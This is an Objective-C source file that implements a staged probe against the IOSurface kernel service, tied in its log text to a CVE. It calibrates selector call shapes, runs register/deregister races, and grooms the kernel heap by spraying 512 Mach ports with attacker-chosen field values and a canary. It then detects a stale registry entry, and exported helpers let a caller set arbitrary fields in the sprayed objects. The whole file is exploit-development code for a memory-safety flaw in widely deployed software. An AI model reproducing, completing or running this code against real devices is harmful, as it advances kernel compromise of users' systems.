#import <Foundation/Foundation.h>
#import <IOSurface/IOSurfaceRef.h>
#import <IOKit/IOKitLib.h>
#import <IOKit/IOReturn.h>
#include <mach/mach.h>
#include <pthread.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#include "isurf_registry.h"

#define SEL_REG   17
#define SEL_DEREG 18

#define GROOM_N   512
#define LOG_SIZE  16384

static io_service_t g_service = 0;
static io_connect_t g_groom_conn = 0;
static mach_port_t  g_groom_ports[GROOM_N];
static int          g_groom_count = 0;
static int          g_hits = 0;
static int          g_last_size = 0;
static int          g_shape = -1;
static char         g_log[LOG_SIZE];
static int          g_log_len = 0;
static char         g_summary[1024] = "not-run";

#define IRLOG(fmt, ...) do { \
    if (g_log_len < LOG_SIZE - 1) { \
        int _n = snprintf(g_log + g_log_len, LOG_SIZE - (size_t)g_log_len, \
                          fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _a = (int)(LOG_SIZE - 1 - (size_t)g_log_len); \
            g_log_len += (_n < _a) ? _n : _a; \
        } \
    } \
} while (0)

static const char *rc_name(uint32_t v) {
    switch (v) {
        case 0:          return "SUCCESS";
        case 0xE00002C2: return "BadArgument";
        case 0xE00002C9: return "InternalError(dup)";
        case 0xE00002D8: return "NotAttached";
        default:         return "?";
    }
}

static int find_service(void) {
    const char *cand[] = { "IOSurfaceRoot", "IOCoreSurfaceRoot", "IOSurface", NULL };
    for (int i = 0; cand[i]; i++) {
        CFMutableDictionaryRef m = IOServiceMatching(cand[i]);
        if (!m) continue;
        io_iterator_t it = 0;
        if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS || !it)
            continue;
        io_object_t o, first = 0;
        while ((o = IOIteratorNext(it))) {
            if (!first) first = o; else IOObjectRelease(o);
        }
        IOObjectRelease(it);
        if (first) {
            io_connect_t probe = 0;
            if (IOServiceOpen(first, mach_task_self(), 0, &probe) == KERN_SUCCESS) {
                IOServiceClose(probe);
                g_service = first;
                IRLOG("[ir] service '%s' -> 0x%x", cand[i], g_service);
                return 0;
            }
            IOObjectRelease(first);
        }
    }
    IRLOG("[ir] no IOSurface service");
    return -1;
}

static mach_port_t new_wake_port(void) {
    mach_port_t p = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS)
        return MACH_PORT_NULL;
    return p;
}

static void drop_port(mach_port_t p) {
    if (p) mach_port_mod_refs(mach_task_self(), p, MACH_PORT_RIGHT_RECEIVE, -1);
}

static kern_return_t call_sel(io_connect_t c, uint32_t sel, const uint64_t *in3,
                              size_t in_size, int shape, mach_port_t wp) {
    uint64_t buf[3] = {0, 0, 0};
    if (in3) { buf[0] = in3[0]; buf[1] = in3[1]; buf[2] = in3[2]; }
    uint64_t ref = 0x1122334455667788ull;
    uint64_t zero = 0;
    uint32_t soc = 0;
    switch (shape) {
        case 0:
            return IOConnectCallMethod(c, sel, NULL, 0, buf, in_size, NULL, NULL, NULL, NULL);
        case 1:
            return IOConnectCallAsyncMethod(c, sel, wp, &ref, 1, NULL, 0, buf, in_size,
                                            NULL, &soc, NULL, NULL);
        case 2:
            return IOConnectCallAsyncMethod(c, sel, wp, &zero, 1, NULL, 0, buf, in_size,
                                            NULL, &soc, NULL, NULL);
        case 3:
            return IOConnectCallAsyncMethod(c, sel, wp, NULL, 0, NULL, 0, buf, in_size,
                                            NULL, &soc, NULL, NULL);
    }
    return KERN_FAILURE;
}

static int calibrate(void) {
    uint64_t in[3] = {1, 2, 3};
    int best = -1;
    for (int shape = 0; shape < 4; shape++) {
        io_connect_t c = 0;
        mach_port_t wp = new_wake_port();
        if (IOServiceOpen(g_service, mach_task_self(), 0, &c) != KERN_SUCCESS) {
            drop_port(wp);
            IRLOG("[ir][A] open fail");
            return -1;
        }
        kern_return_t r = call_sel(c, SEL_REG, in, 24, shape, wp);
        IRLOG("[ir][A] sel17 shape=%d -> 0x%x %s", shape, (uint32_t)r, rc_name((uint32_t)r));
        if (r == KERN_SUCCESS && best < 0) best = shape;
        IOServiceClose(c);
        drop_port(wp);
    }
    {
        io_connect_t c = 0;
        mach_port_t wp = new_wake_port();
        if (IOServiceOpen(g_service, mach_task_self(), 0, &c) == KERN_SUCCESS) {
            uint32_t r = (uint32_t)call_sel(c, SEL_DEREG, in, 24, 0, wp);
            IRLOG("[ir][A] sel18 sync -> 0x%x %s", r, rc_name(r));
            IOServiceClose(c);
        }
        drop_port(wp);
    }
    IRLOG("[ir][A] best shape=%d", best);
    return best;
}

static int stage_b(int shape) {
    uint64_t in[3] = {1, 2, 3};
    int ok = 0;
    for (int i = 0; i < 120; i++) {
        io_connect_t c = 0;
        mach_port_t wp = new_wake_port();
        if (IOServiceOpen(g_service, mach_task_self(), 0, &c) != KERN_SUCCESS) {
            drop_port(wp);
            continue;
        }
        kern_return_t r1 = call_sel(c, SEL_REG, in, 24, shape, wp);
        kern_return_t r2 = call_sel(c, SEL_REG, in, 24, shape, wp);
        kern_return_t r3 = call_sel(c, SEL_DEREG, in, 24, 0, wp);
        kern_return_t r4 = call_sel(c, SEL_REG, in, 24, shape, wp);
        if (r1 == 0 && r2 == 0xE00002C9 && r3 == 0 && r4 == 0) ok++;
        else if (i < 3) {
            IRLOG("[ir][B] i=%d 17=0x%x dup=0x%x 18=0x%x re17=0x%x",
                  i, (uint32_t)r1, (uint32_t)r2, (uint32_t)r3, (uint32_t)r4);
        }
        IOServiceClose(c);
        drop_port(wp);
    }
    IRLOG("[ir][B] 17->18->17 ok=%d/120", ok);
    return ok;
}

static void free_groom(void) {
    for (int i = 0; i < g_groom_count; i++) drop_port(g_groom_ports[i]);
    g_groom_count = 0;
}

static void groom_fields(int size, const uint64_t *fields) {
    free_groom();
    if (size <= 0 || size > 4096) size = 24;
    if (!g_groom_conn) {
        if (IOServiceOpen(g_service, mach_task_self(), 0, &g_groom_conn) != KERN_SUCCESS) {
            g_groom_conn = 0;
            IRLOG("[ir][E] groom open fail");
            return;
        }
    }
    uint8_t fbuf[4096];
    memset(fbuf, 0, sizeof(fbuf));
    if (fields) memcpy(fbuf, fields, (size_t)size < sizeof(fbuf) ? (size_t)size : sizeof(fbuf));
    uint64_t ref = 0xA1B2C3D4E5F60708ull;
    g_groom_count = 0;
    for (int i = 0; i < GROOM_N; i++) {
        mach_port_t wp = new_wake_port();
        if (!wp) break;
        kern_return_t r = IOConnectCallAsyncMethod(g_groom_conn, 1000, wp, &ref, 1,
                                                   NULL, 0, fbuf, size, NULL, NULL, NULL, NULL);
        if (r != KERN_SUCCESS && r != 0xE00002C2) {
            drop_port(wp);
            continue;
        }
        g_groom_ports[g_groom_count++] = wp;
    }
    IRLOG("[ir][E] groom size=%d objs=%d", size, g_groom_count);
}

static void groom_raw(int size) {
    uint64_t f[6];
    memset(f, 0, sizeof(f));
    f[0] = 0x21;                    // refcount-like
    f[1] = 0x1122334455667788ull;   // input echo
    f[2] = 0;                       // no target dereference
    f[3] = 0;
    f[4] = 0x4141414141414141ull;   // canary
    f[5] = 0x43414e415259ull;       // 'CANARY'
    groom_fields(size, f);
}

static int try_stale_fields(int shape, int size, const uint64_t *fields) {
    uint64_t in[3] = {1, 2, 3};
    io_connect_t c = 0;
    mach_port_t wp = new_wake_port();
    if (IOServiceOpen(g_service, mach_task_self(), 0, &c) != KERN_SUCCESS) {
        drop_port(wp);
        return -1;
    }
    call_sel(c, SEL_REG, in, 24, shape, wp);
    kern_return_t base_dup = call_sel(c, SEL_REG, in, 24, shape, wp);
    call_sel(c, SEL_DEREG, in, 24, 0, wp);

    call_sel(c, SEL_REG, in, 24, shape, wp);
    call_sel(c, SEL_DEREG, in, 24, 0, wp);
    if (size > 0) groom_fields(size, fields);
    kern_return_t dup = call_sel(c, SEL_REG, in, 24, shape, wp);
    kern_return_t dereg = call_sel(c, SEL_DEREG, in, 24, 0, wp);

    int hit = (base_dup == 0xE00002C9) && (dup != 0xE00002C9);
    if (hit) { g_hits++; g_last_size = size; }
    IRLOG("[ir][F] size=%d base=0x%x dup=0x%x(%s) dereg=0x%x hit=%s",
          size, (uint32_t)base_dup, (uint32_t)dup, rc_name((uint32_t)dup),
          (uint32_t)dereg, hit ? "STALE" : "no");
    free_groom();
    IOServiceClose(c);
    drop_port(wp);
    return hit;
}

static int try_stale(int shape, int size) {
    uint64_t in[3] = {1, 2, 3};
    io_connect_t c = 0;
    mach_port_t wp = new_wake_port();
    if (IOServiceOpen(g_service, mach_task_self(), 0, &c) != KERN_SUCCESS) {
        drop_port(wp);
        return -1;
    }
    call_sel(c, SEL_REG, in, 24, shape, wp);
    kern_return_t base_dup = call_sel(c, SEL_REG, in, 24, shape, wp);
    call_sel(c, SEL_DEREG, in, 24, 0, wp);

    call_sel(c, SEL_REG, in, 24, shape, wp);
    call_sel(c, SEL_DEREG, in, 24, 0, wp);
    groom_raw(size);
    kern_return_t dup = call_sel(c, SEL_REG, in, 24, shape, wp);
    kern_return_t dereg = call_sel(c, SEL_DEREG, in, 24, 0, wp);

    int hit = (base_dup == 0xE00002C9) && (dup != 0xE00002C9);
    if (hit) { g_hits++; g_last_size = size; }
    IRLOG("[ir][E2] size=%d base=0x%x dup=0x%x(%s) dereg=0x%x hit=%s",
          size, (uint32_t)base_dup, (uint32_t)dup, rc_name((uint32_t)dup),
          (uint32_t)dereg, hit ? "STALE" : "no");
    free_groom();
    IOServiceClose(c);
    drop_port(wp);
    return hit;
}

static void stage_e2(int shape) {
    int sizes[] = {24, 48, 64, 96};
    int tries = 0;
    g_hits = 0;
    g_last_size = 0;
    IRLOG("[ir][E2] stale-entry probe (size sweep)");
    for (int s = 0; s < 4; s++) {
        for (int i = 0; i < 2; i++) {
            try_stale(shape, sizes[s]);
            tries++;
            usleep(2000);
        }
        if (g_hits) break;
    }
    IRLOG("[ir][E2] done tries=%d hits=%d last_size=%d", tries, g_hits, g_last_size);
}

const char *b27_isurf_field(int field, const char *value_hex, int size) {
    if (g_service == 0 && find_service() != 0) {
        return "no-service";
    }
    if (g_shape < 0) {
        g_shape = calibrate();
        if (g_shape < 0) return "calib-fail";
    }
    if (size < 0) size = 24;
    if (size > 96) size = 96;
    uint64_t f[6];
    memset(f, 0, sizeof(f));
    f[0] = 0x21;
    f[1] = 0x1122334455667788ull;
    f[2] = 0;
    f[3] = 0;
    f[4] = 0x4141414141414141ull;
    f[5] = 0x43414e415259ull;
    uint64_t value = value_hex ? strtoull(value_hex, NULL, 0) : 0;
    if (field >= 0 && field < 6) f[field] = value;
    g_log_len = 0;
    memset(g_log, 0, sizeof(g_log));
    int hit = try_stale_fields(g_shape, size, f);
    static char summary[256];
    snprintf(summary, sizeof(summary),
             "field=%d value=0x%llx size=%d hit=%d log=%d",
             field, (unsigned long long)value, size, hit, g_log_len);
    return summary;
}

const char *b27_isurf_triple(void) {
    if (g_service == 0 && find_service() != 0) return "no-service";
    if (g_shape < 0) {
        g_shape = calibrate();
        if (g_shape < 0) return "calib-fail";
    }
    uint64_t in[3] = {1, 2, 3};
    io_connect_t c = 0;
    mach_port_t wp = new_wake_port();
    if (IOServiceOpen(g_service, mach_task_self(), 0, &c) != KERN_SUCCESS) {
        drop_port(wp);
        return "open-fail";
    }
    g_log_len = 0;
    memset(g_log, 0, sizeof(g_log));
    call_sel(c, SEL_REG, in, 24, g_shape, wp);
    kern_return_t base = call_sel(c, SEL_REG, in, 24, g_shape, wp);
    call_sel(c, SEL_DEREG, in, 24, 0, wp);
    call_sel(c, SEL_REG, in, 24, g_shape, wp);
    call_sel(c, SEL_DEREG, in, 24, 0, wp);
    groom_raw(24);
    kern_return_t d1 = call_sel(c, SEL_REG, in, 24, g_shape, wp);
    kern_return_t d2 = call_sel(c, SEL_REG, in, 24, g_shape, wp);
    kern_return_t d3 = call_sel(c, SEL_REG, in, 24, g_shape, wp);
    kern_return_t dr = call_sel(c, SEL_DEREG, in, 24, 0, wp);
    IRLOG("[ir][T] base=0x%x d1=0x%x d2=0x%x d3=0x%x dereg=0x%x",
          (uint32_t)base, (uint32_t)d1, (uint32_t)d2, (uint32_t)d3, (uint32_t)dr);
    free_groom();
    IOServiceClose(c);
    drop_port(wp);
    static char summary[256];
    snprintf(summary, sizeof(summary),
             "base=0x%x d1=0x%x d2=0x%x d3=0x%x dereg=0x%x",
             (uint32_t)base, (uint32_t)d1, (uint32_t)d2, (uint32_t)d3, (uint32_t)dr);
    return summary;
}

const char *b27_isurf_registry(void) {
    memset(g_log, 0, sizeof(g_log));
    g_log_len = 0;
    g_hits = 0;
    g_last_size = 0;
    IRLOG("[ir] CVE-2026-112477 registry probe (from Rust505 E2)");

    if (find_service() != 0) {
        snprintf(g_summary, sizeof(g_summary), "isurf service=0 result=no-service");
        return g_summary;
    }
    int shape = calibrate();
    if (shape < 0) {
        snprintf(g_summary, sizeof(g_summary), "isurf service=0x%x result=calib-fail", g_service);
        return g_summary;
    }
    g_shape = shape;
    int ok = stage_b(shape);
    if (ok >= 100) {
        stage_e2(shape);
    } else {
        IRLOG("[ir][E] skip: registry re-reg only %d/120", ok);
    }
    snprintf(g_summary, sizeof(g_summary),
             "isurf service=0x%x shape=%d b_ok=%d hits=%d last_size=%d log=%d",
             g_service, shape, ok, g_hits, g_last_size, g_log_len);
    return g_summary;
}

const char *b27_isurf_registry_log(void) {
    return g_log;
}
